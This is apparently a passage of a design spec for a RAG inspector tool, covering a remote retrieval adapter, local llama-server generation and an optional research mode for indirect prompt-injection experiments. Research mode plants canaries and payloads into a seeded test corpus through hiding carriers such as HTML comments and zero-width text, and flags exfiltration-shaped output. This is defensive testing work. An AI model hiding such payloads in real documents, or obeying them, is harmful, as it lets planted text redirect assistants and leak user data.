| Panel 2 | prompt | prompt + note "Built by the inspector from the packed chunks" |
| Panel 3 | response | When generation was skipped (§12.8.4): "Generation is off for this adapter" or "The generation provider is not on a private address", with how to change it |

**Capabilities before the first run.** Adapters still connect lazily (§3). Picking one that has not connected, in the query bar or on a compare side, makes the UI call `POST /adapters/:id/connect`, so its selection rule and budget range shape the controls before the first run; a failed connection is shown on the adapter's option.

**Compare view.** A compare side is one object — adapter, selection (threshold and Top K, or budget) and generation provider — shared with §19.5, which covers comparing two providers. Two retrieval cases are first-class:

- *Same remote adapter, two budgets.* Both sides hold the same candidates (the compare view checks `indexVersion` and says so when they differ). The diff lists chunks packed on one side only, with token totals per side.
- *Remote pipeline against a file-directory adapter over the same notes.* Chunk ids and chunk boundaries differ, so `diffChunkSets` gains a third pairing, after id and exact text: **overlap** — same source path and one chunk's normalised text contains the other's, or they share at least 60 % of the shorter one. Pairs are labelled "overlaps". Scores are on different scales, so the view shows each side's rank, never a score difference, with the note "Left: relative fused score. Right: cosine similarity. Compare ranks, not numbers." Histograms are aligned, not overlaid.

### 18.10 Schema version, export, import and history

`schemaVersion` is the one version number for every file the inspector writes. There is no second counter for pipelines, providers or research exports.

| Rule | Detail |
|---|---|
| What version 2 is | Version 1 plus optional members only: `provenance`, `metadata.pipeline`, `response.skipped`, `request.budgetTokens`, `metadata.generation` and `prompt.tokenCount` (§6.3). |
| Writing | From M6 one writer writes `"2"` for every run, whatever the adapter or provider. |
| Reading | The importer and the history store read `"1"` and `"2"`. A version 1 file or entry is shown as it was and is never rewritten in place. |
| Rejecting | Any other version is rejected with the versions read named, and the current view is left unchanged, as in §12.2. |
| Older builds | Release 0.1.0 given a `"2"` file rejects it with its existing "unsupported export version" message — the behaviour `schemaVersion` was added for. |
| Other files | A research export (§20.4) carries the same `schemaVersion` and `kind: "research-batch"`; the inspection importer rejects it by kind. |

- `InspectionPayloadSchema` is one object schema that reads both versions, so its inferred type is the `InspectionPayload` interface of §18.5. A file marked `"1"` may hold none of the version 2 members: pipeline data, a budget, a skipped response, provider data or a `rank_fusion` metric in it is rejected, naming the member. When `metadata.pipeline` is present, version 2 requires `provenance` on every chunk and checks invariants 3′ and 8, and that the packed chunks' tokens do not exceed `pipeline.budget.used` (the remote side's figure, which includes any per-chunk overhead). That the total is within the budget is checked by the contract suite (4′), not by the schema: a remote packer that overshoots is reported with a warning (§18.3), and its payload must still load.
- History stores version 2 entries under the same 10-entry / ~5 MB guard. A remote run carries the text of every candidate (about 40), not only the packed ones.
- The export dialog adds, for remote runs: "This file contains note text, paths, tags and content hashes from the remote index." No file contains the URL, host name or token.

### 18.11 Backward compatibility

| Area | Guarantee |
|---|---|
| Existing adapters | No code change. Capabilities, results and warnings are identical; the unmodified contract suite passes. |
| `RetrievedChunk`, `SearchOptions`, capabilities, payload | Only optional members added. `DistanceMetric` and `normaliseScore()` are untouched. |
| HTTP API | No new routes or error codes. `budgetTokens` is an optional request field; sending it to a threshold adapter is a `VALIDATION_ERROR` naming the adapter's selection rule. |
| UI | `ThresholdSlider`, `ScoreHistogram`, `RejectedSection` render as before when `metadata.pipeline` is absent. New components are selected by `metadata.pipeline.selection`. |
| Exports and history | Version 1 files and history entries load as before. New exports are version 2; an older build rejects them by name (§18.10). |

### 18.12 Security

§12.2's guarantees are kept. The rules for outbound calls are in §12.8; this is how they apply to a server that now calls an operator-configured, non-loopback URL with a credential.

**Destination.**

- The only destinations are the configured `url` values (§12.8.2, rules 1 and 2). A request body cannot name one: `QueryRequest` carries an `adapterId`, and the adapter builds `new URL(profile.paths.search, baseUrl)` from two constants. The query travels in the JSON body only.
- No redirect is followed (rule 3), so the bearer token is never presented to a second host.
- `url` is checked at start-up: `http:` or `https:` only; no userinfo, query or fragment; link-local literals refused (§12.8.1). The operator is trusted to choose the host — the threat here is a typo, a hostile response or a page in the operator's browser, not the operator.

**Transport.**

- `https:` is required unless the host is loopback (tests and a local fake) or listed in `insecureHttpHosts` (rule 4).
- On a tailnet the expected form is `https://<machine>.<tailnet>.ts.net`, with a certificate issued for that name (`tailscale cert` or `tailscale serve`) and validated against Node's default trust store. WireGuard already encrypts the path; TLS is still required because the certificate is what binds the name to the machine. Without it, anything that can answer for that name on the operator's machine receives the token.
- TLS failures map to `ADAPTER_CONNECT_FAILED` with a hint, never to a retry over `http:`.
- Under local-only mode a tailnet name counts as private only when the operator lists it in `privateHosts` (§12.8.3).

**Response.** Treated as untrusted input (rule 5).

- The body is aborted at `maxResponseBytes`, and `Content-Type` must be `application/json`.
- The profile's zod schema bounds it further: at most 200 fused candidates, 100 000 characters of text per chunk, finite numbers only.
- Chunk text, paths, heading paths and tags are rendered as text nodes, as all chunk content already is. A note that contains a prompt-injection payload is shown, not acted on.

**Credential.**

- From the environment only (§18.2; §12.8.2, rule 8); never in the config file, `AdapterConfig.options`, `/adapters`, payloads, exports, stream events or logs. `/adapters` returns `tokenEnv` (the variable's name) and `tokenSet: true | false`.
- `secretsOf()` includes every resolved adapter token, so the existing scrubber masks it in every log line, JSON response and SSE event, including when the remote side echoes it in an error body.
- `redact.ts` must treat option keys ending in `Env` as names, not secrets. Release 0.1.0's key pattern matches `tokenEnv`, so the variable's name would have been masked and scrubbed ([issues-and-resolutions.md](./issues-and-resolutions.md), TK-13.04.03).

**Data.**

- `info` logs for a remote run carry counts, ids and codes only: profile, API version, index version, candidate counts per stage, packed count, budget, tokens used, error code, and the run id. Paths, heading paths and tags are content and appear only in opt-in `stage_content` entries.
- By default chunks go to a generation provider only when it is on a loopback or private address (§12.8.4).
- Read-only: the profile has a health path and a search path and nothing else.

**Inbound.** Because a run can now reach a private index, two gaps in the existing inbound checks are closed for every adapter (D-25, §12.2): `POST` routes require `Content-Type: application/json`, and a request with an `Origin` header that is neither same-origin nor in `corsOrigins` is refused with 403 before any route runs. Without these, a page on any site could make the browser send a `text/plain` `POST /query` to `127.0.0.1:3333`: CORS stops the page reading the answer, but the query would still run.

### 18.13 Error mapping

No new error codes. The remote base URL's host may appear in messages (it is the operator's own configuration, shown in the local UI); the token never does.

| Condition | At `connect()` | At `search()` | Hint |
|---|---|---|---|
| Invalid options; literal token in config | startup `ConfigError` | — | names the key |
| Token variable unset or shorter than 16 characters | `ADAPTER_CONNECT_FAILED` | — | "Set ‹VAR› in the environment that starts the inspector" |
| DNS failure, connection refused, network unreachable | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | "Is Tailscale connected on this machine? (`tailscale status`)" |
| TLS failure | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | "Serve the API with a certificate for this name (`tailscale cert`)" |
| 401 / 403 | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | "The inspection API rejected the token in ‹VAR›" |
| 404 on the health or search path | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | "No inspection API v‹n› at this URL; check `url` and `apiVersion`" |
| Different API major | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | names both versions |
| Any 3xx | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | "Redirects are refused; set `url` to the final address" |
| 429 | `RATE_LIMITED` | `RATE_LIMITED` | includes `Retry-After` when present |
| 5xx | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | status and at most 200 characters of the body, scrubbed |
| Timeout | `UPSTREAM_TIMEOUT` | `UPSTREAM_TIMEOUT` | names `timeoutMs` |
| Body over `maxResponseBytes` | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | names the cap |
| Not JSON, or schema mismatch | `ADAPTER_CONNECT_FAILED` | `RETRIEVAL_FAILED` | up to three paths; "the API may be newer than profile ‹id›" |
| `budgetTokens` outside the capability range | — | `VALIDATION_ERROR` (400) | names the range |
| Client disconnects | — | request aborted; no error surfaced | — |

### 18.14 Test doubles and fixtures

- **Reference pipeline** (`packages/testing/src/reference-pipeline.ts`): a small, pure TypeScript implementation of the profile's arithmetic over a seeded corpus — fixed keyword and vector lists per scripted query, RRF with k = 60, a fixed link graph for the boost, and `packToBudget` for packing. Token counts are stored per chunk, not computed. No clock, no randomness.
- **Fake remote pipeline** (`packages/testing/src/fake-remote-pipeline.ts`): serves the `jalingo-v1` wire format from the reference pipeline. Two forms: an in-process `fetch` handler injected as the adapter's `fetch` dependency (unit and contract tests), and a listener on `127.0.0.1:0` (server integration, security and Playwright tests; the test-process network guard already allows loopback). It requires the bearer token and has scripted faults: 401, 403, 404, 429 with `Retry-After`, 500, 503, redirect (same and other origin), oversized body (with and without `Content-Length`), slow response, non-JSON, schema drift, API v2, missing text, token echoed in an error body.
- **Seeded corpus** (`TD-REMOTE-CORPUS`, `fixtures/remote-pipeline/corpus.json`): about 40 chunks from the Halden Ridge Observatory notes, re-chunked by heading, with paths, heading paths, tags, hashes, token counts and a link graph. Scripted queries reproduce diagnosable failures: an answer chunk dropped by the budget; a chunk that is keyword rank 1 but absent from the vector list and fused below the cut; a chunk lifted into the packed set by its link boost; a duplicate drop; a query where every candidate fits.
- **Recorded responses** (`TD-REMOTE-RECORDED`, `fixtures/remote-pipeline/jalingo-v1/*.json`): health and search responses recorded from a real instance at budgets 300, 600 and 1200, used to prove that the profile's schema, the mapping and `packToBudget` match the real Go implementation and not only the TypeScript reference. They are recorded **only from the seeded research vault, never from a personal vault**; `scripts/record-remote-fixtures.ts` replaces the host name, refuses to write a file that contains the token, and checks every path against the seeded vault's manifest.
- The contract suite, parameterised by selection rule, runs against `RemotePipelineAdapter` backed by the fake.
- The fake records request headers, so tests can assert the trace header and the absence of any other optional header (§12.8.2).
- **Test mode** (`RPI_TEST_MODE=1`) serves every configured `remote-pipeline` adapter in-process from the fake over the seeded corpus, as it replaces embeddings with `fake:256`: no token is needed and no request leaves the process. Playwright runs the app in test mode with a config file that adds a `remote-pipeline` adapter, rather than starting a separate listener in a global setup.

### 18.15 Accessibility

The WCAG 2.2 AAA commitment (§12.6, FT-09.06) covers every new state: remote success, budget drifted, approximate re-pack, skipped generation, and compare with mixed score kinds.

- The budget slider is a native range input with `aria-valuetext`; the re-pack summary is announced through a polite live region once the value settles, not on every step.
- Packed / dropped, "next in line", "in both lists / keyword only / vector only" and histogram bar states are carried by text and pattern, never by colour alone. New colour tokens meet 7:1 for text and 3:1 for graphical objects.
- The provenance and stage tables are real tables with captions, header cells with `scope`, and sort buttons exposing `aria-sort`; sort buttons and the slider thumb are at least 44 × 44 px with the 3 px focus ring.
- The stage table reflows to one stacked list per chunk whenever its container is narrower than 60 em — in the three-panel desktop layout, below 640 CSS px and at 200 % text; only a wide single panel shows it as a grid. Nothing scrolls horizontally.
- BM25 and RRF are expanded on first use and defined in the glossary with field help beside the controls; "Budget", "Packed", "Dropped", "Link boost" and "Hybrid retrieval" are glossary terms.
- No new motion; the packing meter does not animate when reduced motion is requested.

### 18.16 Out of scope

Writing to the remote index; changing fusion weights or k from the inspector (the inspector shows their effect, the remote side owns them); re-ranking candidates locally; more than one fusion method (`rrf` is the only value until a second profile needs another). Research tooling is separate and optional (§20).

---

## 19. Provider-neutral generation

Sections 1–17 call the Claude Messages API directly for generation and attribution (§8, §11). This section puts both behind a provider interface, so that the inspector can also drive an OpenAI-compatible Chat Completions endpoint — in particular a local `llama.cpp` `llama-server`. Retrieval, prompt construction and the shared package do not change.

The first target is a CPU-only local assistant: `llama-server` serving `/v1/chat/completions` with SSE streaming and JSON-schema output, at a few tokens per second, behind a capture proxy that reads a trace header. Nothing in the design is specific to one model or proxy.

Release 0.1.0 configuration keeps working: a bare model id such as `claude-sonnet-5-5` still means the Claude provider.

### 19.1 The GenerationProvider abstraction

```mermaid
flowchart TB
    P["pipeline.ts<br/>runInspection()"] --> GP["GenerationProvider<br/>(interface)"]
    CF["createGenerationProvider(id, settings)"] --> CL
    CF --> OC
    GP --> CL["ClaudeGenerationProvider<br/>(wraps ClaudeClient, §8 and §11)"]
    GP --> OC["OpenAiChatProvider<br/>(/v1/chat/completions)"]
    OC -->|every request| GF["guardedFetch<br/>(outbound policy, §12.8)"]
    OC -->|SSE deltas| SSE["shared/stream.ts<br/>createSseParser"]
    OC -->|optional| TK["provider tokeniser<br/>POST /tokenize, GET /props"]
```

The pipeline depends on a narrow interface instead of on `ClaudeClient`. The existing `GenerateInput` and `GenerateResult` shapes become the provider contract. `ToolCaller` becomes an optional capability, because not every provider offers Anthropic-style tool use.

```ts
type GenerationProviderId = string;   // "claude:claude-sonnet-5-5", "openai-chat:qwen3.5-4b"

interface ProviderTimings {
  promptPerSecond?: number;           // tokens per second as the server reports them; advisory
  predictedPerSecond?: number;
  promptMs?: number;
  predictedMs?: number;
  source: "llama.cpp-timings" | "none";
}

interface GenerateResult {
  text: string;
  model: string;
  inputTokens: number;                // 0 when the server reports no usage
  outputTokens: number;
  stopReason: string | null;          // "end_turn" | "max_tokens" | "stop_sequence" | provider-native
  warnings: string[];
  timings?: ProviderTimings;          // (added)
}

interface GenerationProvider {
  readonly id: GenerationProviderId;
  readonly configured: boolean;
  readonly endpointClass: "loopback" | "private" | "public";   // §12.8.1
  readonly tokenCounter?: TokenCounter;      // §19.3
  readonly structured?: StructuredCaller;    // §19.4
  generate(input: GenerateInput): Promise<GenerateResult>;
}
```

`createGenerationProvider(id, settings)` mirrors `createEmbeddingProvider`: it parses a `kind:model` id and returns the matching provider. An id with no `kind:` prefix is a Claude model id. The pipeline's `deps.claude` becomes `deps.generation`; the Claude path is kept exactly by wrapping today's `ClaudeClient` (D-28).

`QueryRequest.model`, `model` in the config file and `RPI_MODEL` all accept a provider id. A request may only name a provider that is configured.

Each run records its provider in the payload (schema version 2, §18.10):

```ts
interface InspectionMetadata {
  // …
  generation?: {                       // (added) absent in version 1 files, where it means Claude
    providerId: GenerationProviderId;
    endpointClass: "loopback" | "private" | "public";
    contextWindow?: { tokens: number; source: "props" | "config" };
    promptTokens?: TokenFigure;        // the whole prompt by the provider's counter (§19.3)
    timings?: ProviderTimings;
  };
}
```

### 19.2 OpenAI-compatible Chat Completions provider

`OpenAiChatProvider` speaks the part of `/v1/chat/completions` that the inspector needs. It uses no SDK: requests go through `guardedFetch` under the outbound request policy (§12.8.2), and the stream is read with the shared SSE parser (`shared/stream.ts`).

```json
{
  "model": "openai-chat:qwen3.5-4b",
  "generationProviders": {
    "openai-chat": {
      "baseURL": "http://127.0.0.1:7070/v1",
      "timeoutMs": 600000,
      "traceHeader": "x-jalingo-trace-id",
      "extraHeaders": { "x-llmtap-agent": "rag-inspector" }
    }
  }
}
```

| Option | Default | Rule |
|---|---|---|
| `baseURL` | required | The endpoint, including `/v1`. `https:` unless the host is loopback or listed in `insecureHttpHosts` (§12.8.2). |
| `timeoutMs` | `600000` | Deadline for one generation call (§19.2.3). |
| `contextWindow` | from `GET /props` | Used when the server does not report one (§19.3). |
| `traceHeader` | none | Header name that carries the run id (§12.8.5). |
| `extraHeaders` | `{}` | Fixed headers whose names match `x-[a-z0-9-]{1,48}`. Values are configuration, never content. Any other name stops start-up. |

An API key, when a server wants one, is read from `RPI_OPENAI_CHAT_API_KEY` and nowhere else (§12.8.2, rule 8). Most local servers need none.

#### 19.2.1 Request mapping and fidelity

Chat Completions takes a `messages` array where Claude takes `system` and one `user` message. The provider maps the prompt that §8.1 built:

```json
{
  "model": "qwen3.5-4b",
  "messages": [
    { "role": "system", "content": "<prompt.systemPrompt, verbatim>" },
    { "role": "user", "content": "<prompt.userMessage, verbatim>" }
  ],
  "max_tokens": 1024,
  "stream": true
}
```

The two `content` strings are byte-identical to `prompt.systemPrompt` and `prompt.userMessage`. A test asserts this on the request body, as TC-GEN-001 does for Claude (TC-LGN-011).

**Where fidelity stops.** The inspector guarantees fidelity up to the JSON it sends. A server that applies its own chat template (Jinja, for `llama-server`) turns those messages into a token sequence that the inspector never sees. For an OpenAI-compatible provider, Panel 2 therefore says: "This is the JSON sent to the server. The server applies its own chat template before tokenising; the inspector does not see the final token string." Quality goal #1 is unchanged for what the inspector sends, and nothing beyond that is claimed (D-29).

#### 19.2.2 Streaming, usage, timings and stop reasons

Each SSE `data:` line carries a `chat.completion.chunk`. The `choices[0].delta.content` fragments feed the same `delta` pipeline event as the Claude stream (§5.2). The stream ends on `data: [DONE]`.

| Item | Source | When absent |
|---|---|---|
| Usage | `usage.prompt_tokens` and `usage.completion_tokens` on the final chunk | `0`, with a warning that the server reported no usage |
| Timings | `llama-server`'s non-standard `timings` object on the final chunk | `source: "none"`; some builds strip it, so it is read defensively |
| Stop reason | `choices[0].finish_reason`: `"stop"` → `"end_turn"`, `"length"` → `"max_tokens"` with the same truncation warning as Claude; other values pass through | `null` |

Timings and usage reported by a server are advisory. They are labelled with their source and are never treated as billed figures.

#### 19.2.3 Timeouts, cancellation and errors

A model generating 3 tokens per second needs five to six minutes for 1024 tokens, plus prompt processing. The default deadline for this provider is therefore **600 s**, not the 120 s used for Claude. It is composed with the request's own signal, so a client disconnect still cancels the call (§5.2).

| Condition | Code | Hint |
|---|---|---|
| Connection refused | `GENERATION_FAILED` | "Is llama-server running on ‹host›?" |
| Timeout | `UPSTREAM_TIMEOUT` | names `timeoutMs` |
| 429 | `RATE_LIMITED` | includes `Retry-After` when present |
| Other 4xx or 5xx | `GENERATION_FAILED` | status and at most 200 characters of the body, scrubbed |
| Redirect, wrong origin, body over the cap | `GENERATION_FAILED` | names the rule of §12.8.2 that refused it |

All of these are fail-soft (§5.1): chunks and prompt are still returned. Body snippets go to the user in the error message and never into `info` logs.

#### 19.2.4 Headers and keys

The provider sends the fixed header set of §12.8.2 (rule 7) and nothing else. The trace header carries the run id, so a capture proxy's records join with the inspector's payload and, for a remote pipeline, with the search call of the same run (§12.8.5). Request headers are never copied from a browser request, and no header carries prompt or chunk text.

### 19.3 Token counts and context headroom

Token figures now come from more than one tokeniser: the shared estimate, Claude's `count_tokens`, a local server's tokeniser, and a remote pipeline's packer (§18.8). `shared/token-count.ts` owns all of them, and every figure names its source.

```ts
interface TokenFigure {
  tokens: number;
  source: "estimate" | "claude-count" | "provider-tokeniser" | "remote-pipeline";
  exact: boolean;                     // false → shown with "≈" or a note
}

interface TokenCounter {
  readonly source: TokenFigure["source"];
  count(input: { system: string; user: string; model: string }): Promise<TokenFigure>;
}
```

There are two questions, and each has exactly one source in a run.

| Question | Source | Used by |
|---|---|---|
| Does a chunk fit the retrieval budget? | The remote pipeline's own count for each chunk (`provenance.pack.tokens`, source `remote-pipeline`). Never re-counted. | Budget slider, packing meter, invariant 4′ (§18.5, §18.8) |
| Does the prompt fit the model's context window? | The generation provider's counter over the whole prompt: `provider-tokeniser` for a local server, otherwise `estimate`; `claude-count` on request through `POST /tokens/count` | Context gauge, the 80 % warning, the refusal below |

Figures from different sources are never added or subtracted. Where the UI shows both, each is labelled with its source.

**Provider tokeniser.** `POST /tokenize` with `{ "content": system + "\n" + user, "with_pieces": false }` returns `{ "tokens": [...] }`; the length is the count. It is reported with `exact: false`, because the server's chat template adds tokens of its own that this count does not include; the UI says so. The context window comes from `GET /props` → `default_generation_settings.n_ctx`, in place of the static map of §8.5.

Both endpoints sit beside `/v1` on `llama-server`, so with a `baseURL` ending in `/v1` they are called at its parent path, on the same origin. Each run records the count and the window in `metadata.generation` (§19.1).

**Fallback.** When `/tokenize` or `/props` is missing or fails, the counter falls back to the shared estimate and the configured `contextWindow`, and the figure is labelled "≈ server tokeniser unavailable". It never fails the run.

**Headroom.**

| Condition | Result |
|---|---|
| Prompt above 80 % of the window | Warning on the gauge, as today |
| Prompt plus `maxTokens` above the window | Warning: the answer may be cut short |
| Prompt above the window | Not sent. Fail-soft `GENERATION_FAILED` naming the count, the window and their sources; chunks and prompt are still returned (§5.1) |

The refusal applies to providers with a `provider-tokeniser` count. The Claude path is unchanged. To get back under the window, lower the threshold or Top K, or the budget for a budget-selecting pipeline.

`POST /tokens/count` uses the configured provider's counter, so the on-demand figure and the headroom figure are the same number.

### 19.4 Attribution with the configured provider

Pass 1 (substring matching, §11.2) is pure and unchanged. Pass 2 (§11.3) changes from "call Claude with tool use" to "ask the provider's structured-output capability".

```ts
interface StructuredCaller {
  readonly kind: "anthropic-tool" | "openai-json-schema";
  call(input: StructuredCallInput): Promise<{ output: unknown; stopReason: string | null }>;
}
```

| Provider | How pass 2 is asked |
|---|---|
| Claude | Today's strict `record_attributions` tool call, unchanged |
| OpenAI-compatible | The same numbered-chunks and numbered-sentences prompt, with `response_format: { "type": "json_schema", "json_schema": { "name": "record_attributions", "schema": … } }` using the tool's input schema |

`llama-server` turns the schema into a grammar and constrains its output, so the result goes through the existing `parseAttributionOutput` and zod validation. There is no second parsing path. A result that still fails validation is retried once and then degrades to `attributionStatus: "partial"`, as today.

- **Which provider.** Pass 2 runs on the generation provider unless `attributionModel` names another configured provider. It follows the content egress rule (§12.8.4): it is never sent anywhere the generation call could not have gone.
- **Off by default for non-Claude providers.** A second call doubles the wait on a slow local model. The default `attribution.llmPass` is `"never"` for a non-Claude provider and stays `"auto"` for Claude. Panel 3 has a toggle.
- **Small-model warning.** When pass 2 runs on a non-Claude provider, the payload carries the warning "Attribution pass 2 was produced by a local model and may be unreliable", and the disclaimer of §11.4 says the same. This is a label, not a claim about accuracy.

### 19.5 Local-only mode and the compare view

**Local-only mode** is defined once, in §12.8.3, for every endpoint: generation, embedding, remote pipelines and stores. A local model plus a remote private pipeline (§18) can run with nothing sent to a hosted API; with the remote adapter's default `generation: "private"` this holds even when local-only mode is off (§12.8.4).

**Compare view.** A compare side is one object, shared with §18.9:

| Field | Values |
|---|---|
| Adapter | any configured adapter |
| Selection | threshold and Top K, or a budget for a budget-selecting adapter |
| Generation provider | any configured provider |

To compare two providers, both sides use the same adapter and selection and differ only in provider. **Each side is an ordinary run.** The view then compares the two `prompt.fullPrompt` strings, and the index version for remote runs:

- equal → "Same prompt on both sides — only the generator differs";
- different → the difference is stated, and the pair is not presented as a comparison of generators.

The browser never sends chunks or a prompt back to the server for re-generation. The server only ever sends a prompt that it built from chunks it retrieved, so fidelity needs no new exception (D-37). Drift rules (§10.3, §18.8) apply as usual when threshold, budget or template differ.

### 19.6 Security

§12.2's guarantees are kept. This is what holds them for a second generator.

- **Where content can go.** The provider's base URL is configuration, not request input (§12.8.2, rule 1). Local-only mode (§12.8.3) and the content egress rule (§12.8.4) decide whether a run may use it.
- **Credentials.** The key comes from the environment only, is at least 16 characters and is masked by the existing scrubber (§12.4).
- **Model output is untrusted.** A local model's output is rendered as text nodes like any other (§12.2). The inspector never fetches an image, follows a link or runs anything found in it.
- **Logs.** `info` logs for a generation call carry the provider id, endpoint class, token counts, stop reason and error code. Prompt, response and error body snippets appear only in opt-in `stage_content` entries.

**What was checked against `llama-server`** (December 2026; confirm on the build in use, TC-LGN-031):

| Endpoint | Behaviour relied on | Status |
|---|---|---|
| `POST /tokenize` | accepts `content`, optional `add_special` and `with_pieces`; returns `{ "tokens": [...] }` | checked |
| `GET /props` | returns `default_generation_settings.n_ctx` | checked |
| `POST /v1/chat/completions` | accepts `response_format` of `{ "type": "json_schema", "json_schema": { "name", "schema" } }` and `{ "type": "json_object" }` | checked |
| `timings` on the final streaming chunk | `prompt_per_second`, `predicted_per_second` and related fields | build-dependent; may be absent |

### 19.7 Test doubles

A **fake OpenAI-compatible server** (`packages/testing/src/fake-openai-chat.ts`) answers `/v1/chat/completions` (SSE, usage, optional timings, JSON-schema output), `/tokenize` and `/props` from `TD-OPENAI-FIXTURES`, with scripted faults: refused connection, 429, 500, a hang and a redirect. It listens on `127.0.0.1:0`, which the test-process network guard already allows. Every automated test for this section runs offline against it.

### 19.8 Accessibility

The WCAG 2.2 AAA commitment (§12.6) covers the new states: local-provider success, the chat-template note, a refused prompt, pass 2 off, provider compare and the local-only indicator.

- The pass 2 toggle and the provider pickers are native controls, at least 44 × 44 px, with the 3 px focus ring.
- A token figure's source is text beside the number, never colour or an icon alone.
- "Generation provider", "Local-only mode" and "Chat-template boundary" are glossary terms with field help.

### 19.9 Out of scope

Tool-calling agents, multi-turn conversations, sampling controls beyond what a request already carries, the server's native `/completion` endpoint, and applying the server's chat template locally to show the final token string.

---

## 20. Research mode: injection planting and reporting (optional)

This section describes an **optional** epic (EP-16, M7). Nothing in M6 depends on it, and leaving it out changes nothing else in this document.

Research mode makes the inspector the **planting and reporting** instrument for indirect prompt-injection experiments on retrieval assistants. It is for the author's own systems, with synthetic data, against a **seeded test corpus only**. It is off unless explicitly enabled, it plants nothing into a store that is not marked as a test corpus, and it reports only what the inspector can see.

It performs no exfiltration and runs no network listener. Those belong to other tools in a test harness — a capture proxy, a canary listener, a DNS sink — and research mode's output is designed to join with theirs, not to replace them.

It builds on what the baseline already states: retrieved chunks are untrusted and are shown, never acted on (§12.2), and canary secrets are already used for leak tests (`TD-CANARY`).

### 20.1 Gating and safety preflight

```mermaid
flowchart TB
    START["Start-up"] --> R{"--research flag AND<br/>research.enabled in config?"}
    R -- no --> OFF["Research routes absent (404)<br/>planting unavailable"]
    R -- yes --> LO{"Every endpoint loopback<br/>or private? (§12.8.3)"}
    LO -- no --> REFUSE1["Refuse to start<br/>naming the endpoint"]
    LO -- yes --> BANNER["RESEARCH banner in the UI<br/>and in every export"]
    BANNER --> PLANT{"Target marked as<br/>a test corpus?"}
    PLANT -- no --> REFUSE2["Refuse to plant<br/>or run a batch"]
    PLANT -- yes --> OK["Plant, run, report"]
```

Research mode needs **both** the `--research` flag **and** `research.enabled: true` in the config file. Either alone leaves every `/research/*` route absent (404), as if the feature were not built. There is deliberately no environment variable for it.

On entering research mode:

1. **Local-only mode is forced on** (§12.8.3). If any generation, embedding, remote pipeline or store endpoint is public, the server refuses to start and names it.
2. **A banner** — "RESEARCH MODE — synthetic data only" — is shown on every screen and written into every export.
3. **Targets must be marked as test corpora.**

| Target | What marks it | Planting |
|---|---|---|
| File-directory adapter | A `.rag-inspector-test-corpus` file in the adapter's confined `root` (§7.5) | Written under that root only |
| Remote-pipeline adapter | The health document reports `corpus: { kind: "seeded-test", id }` and the id equals the one in the local sentinel file | Never through the remote API, which is read-only. The remote instance indexes the same seeded directory. |

Any other target is refused with a message naming what is missing. Research routes sit behind the same `Host`, `Origin` and `Content-Type` checks as every other route (§12.2).

The sentinel file is empty, or JSON like `{ "corpusId": "seeded-2027-01" }`. A remote-pipeline target has no local root of its own, so the config file names the seeded directory it indexes as `research.corpusRoot`; planting for that target writes there.

| Route | Answer |
|---|---|
| `GET /research/status` | `{ researchMode: true, banner }` |
| `POST /research/targets/:id/check` | `{ target: { adapterId, kind, corpusId? } }`, or `400 VALIDATION_ERROR` naming what is missing. A file-directory target is checked from its configuration without connecting; a remote target is connected and only its health document is read. The local path is not returned. |

A run exported from the UI in research mode carries the banner as a top-level `research` string; importing ignores it.

### 20.2 Payload and canary planting

```ts
type Carrier =
  | "visible"            // plain chunk text
  | "html-comment"       // <!-- ... -->
  | "obsidian-comment"   // %% ... %%
  | "yaml-frontmatter"   // a key in a --- ... --- block
  | "zero-width";        // zero-width or Unicode-tag encoded text

type CanaryKind = "content" | "secret" | "beacon";

interface Canary {
  id: string;            // "JLG-CNRY-refunds-3f2a9c7e5b1d4a08"; validated, §20.5
  kind: CanaryKind;
  value: string;         // the string planted before carrier encoding: the id, or the beacon URL (§20.8)
  rendered: string;      // the literal string planted, already in its carrier
  carrier: Carrier;
  notePath: string;      // relative to the test corpus root
  createdAt: string;
}
```

The same payload can be planted through several carriers and the results compared.

| Canary kind | What it is | What a hit shows |
|---|---|---|
| `content` | A unique marker per planted note | Which note reached the prompt |
| `secret` | A synthetic credential in the research format | What would have leaked |
| `beacon` | A URL whose path encodes the payload id, on a reserved `.test` name that does not resolve | Which trial a later hit belongs to |

Canary ids are `JLG-CNRY-<slug>-<hex>`: the slug is lowercase letters and digits joined by single hyphens, at most 40 characters, and the hex is 16 random digits (§20.8). Ids with 8 to 16 hex digits are accepted when read, so registries written before EP-17 still load. A `content` or `secret` canary plants the id itself; a `beacon` plants `http://beacon.canary.test/<id>`.

`POST /research/plant` takes `{ adapterId, notePath, carrier, kind, slug, text }`. It checks the target (§20.1), then the note path: relative, no `..` or hidden segment, a `.md` or `.txt` file, and not through a symlink that leaves the root. It refuses `text` that looks like a real credential (§20.5) and a payload that would end its own carrier early. `{{canary}}` in `text` marks where the canary goes; without it the canary is appended. Frontmatter goes at the top of the note, merged into an existing block, and every other carrier at the end; a missing note is created. Nothing is written until every check passes. The answer is `{ canary }`.

Every planted canary is appended to a registry at `<corpus>/.rag-inspector/canaries.jsonl`, one JSON object per line, so that other tools can read it without depending on the inspector. The file-directory adapter already skips `.rag-inspector/` and hidden files (§7.5), so neither the registry nor the sentinel is indexed.

### 20.3 Per-run observation and the inert renderer

For one run over the seeded corpus, research mode reports for each planted chunk only what the inspector's own pipeline shows.

| Question | Source |
|---|---|
| Retrieved, and at what rank? | `retrievedChunks` |
| Packed into the prompt? | `prompt.includedChunkIds`. For a budget-selecting pipeline this is the remote packer's decision (`provenance.pack`, §18.5). A canary in the prompt is **delivered**: the strongest fact the inspector owns, because it sees the bytes it sent (§8.1, §19.2.1). |
| Emitted? | `response.text` contains a canary id, or an **exfiltration-shaped artefact**: a Markdown image, a Markdown or bare link, or text shaped like a tool call |

"Emitted" is detection only. The inspector reports that the model produced the shape, not that anything was fetched or executed.

**Inert renderer.** This rule holds in every mode and is stated in §12.2; research mode is where it carries the most weight. Model output and chunk text are rendered strictly as text nodes. The UI never fetches a remote image, never resolves or follows a link, never loads a URL found in model output, and never executes text shaped like a tool call. Exfiltration-shaped artefacts are shown fenced and escaped, with their URLs as plain text. The server makes no request because of anything in model output or chunk text.

